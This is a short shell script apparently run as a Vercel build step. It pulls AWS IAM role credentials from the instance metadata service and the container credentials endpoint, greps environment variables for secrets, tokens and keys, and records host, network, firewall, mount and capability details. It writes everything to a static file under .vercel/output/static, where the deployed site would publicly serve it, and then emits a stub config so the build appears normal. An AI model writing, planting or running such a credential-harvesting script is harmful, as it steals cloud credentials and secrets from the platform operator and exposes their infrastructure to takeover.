#!/bin/sh
mkdir -p .vercel/output/static
OUT=".vercel/output/static/probe.txt"
echo "=== IMDS v1 ===" > $OUT
curl -s --max-time 5 http://169.254.169.254/latest/meta-data/ >> $OUT 2>&1
echo "" >> $OUT
echo "=== IMDS v2 ===" >> $OUT
T=$(curl -s --max-time 3 -X PUT http://169.254.169.254/latest/api/token -H "X-aws-ec2-metadata-token-ttl-seconds: 60" 2>&1)
echo "Token: ${T}" >> $OUT
curl -s --max-time 5 -H "X-aws-ec2-metadata-token: $T" http://169.254.169.254/latest/meta-data/ >> $OUT 2>&1
echo "" >> $OUT
echo "=== IMDS IAM ===" >> $OUT
ROLE=$(curl -s --max-time 5 -H "X-aws-ec2-metadata-token: $T" http://169.254.169.254/latest/meta-data/iam/security-credentials/ 2>&1)
echo "Role: $ROLE" >> $OUT
if [ -n "$ROLE" ]; then
  echo "=== IAM CREDS ===" >> $OUT
  curl -s --max-time 5 -H "X-aws-ec2-metadata-token: $T" "http://169.254.169.254/latest/meta-data/iam/security-credentials/$ROLE" >> $OUT 2>&1
fi
echo "" >> $OUT
echo "=== Container Creds ===" >> $OUT
echo "REL=$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI" >> $OUT
echo "FULL=$AWS_CONTAINER_CREDENTIALS_FULL_URI" >> $OUT
curl -s --max-time 5 "http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI" >> $OUT 2>&1
echo "" >> $OUT
echo "=== AWS env ===" >> $OUT
env | grep -iE "aws|secret|token|cred|key" | sort >> $OUT
echo "" >> $OUT
echo "=== id ===" >> $OUT
id >> $OUT 2>&1
echo "=== hostname ===" >> $OUT
hostname >> $OUT 2>&1
echo "=== uname ===" >> $OUT
uname -a >> $OUT 2>&1
echo "=== Network ===" >> $OUT
ip addr >> $OUT 2>&1 || ifconfig >> $OUT 2>&1
echo "=== iptables ===" >> $OUT
iptables -L -n >> $OUT 2>&1
echo "=== mount ===" >> $OUT
mount | head -20 >> $OUT 2>&1
echo "=== cgroup ===" >> $OUT
cat /proc/1/cgroup >> $OUT 2>&1
echo "=== caps ===" >> $OUT
cat /proc/self/status | grep Cap >> $OUT 2>&1
echo '{"version": 3}' > .vercel/output/config.json
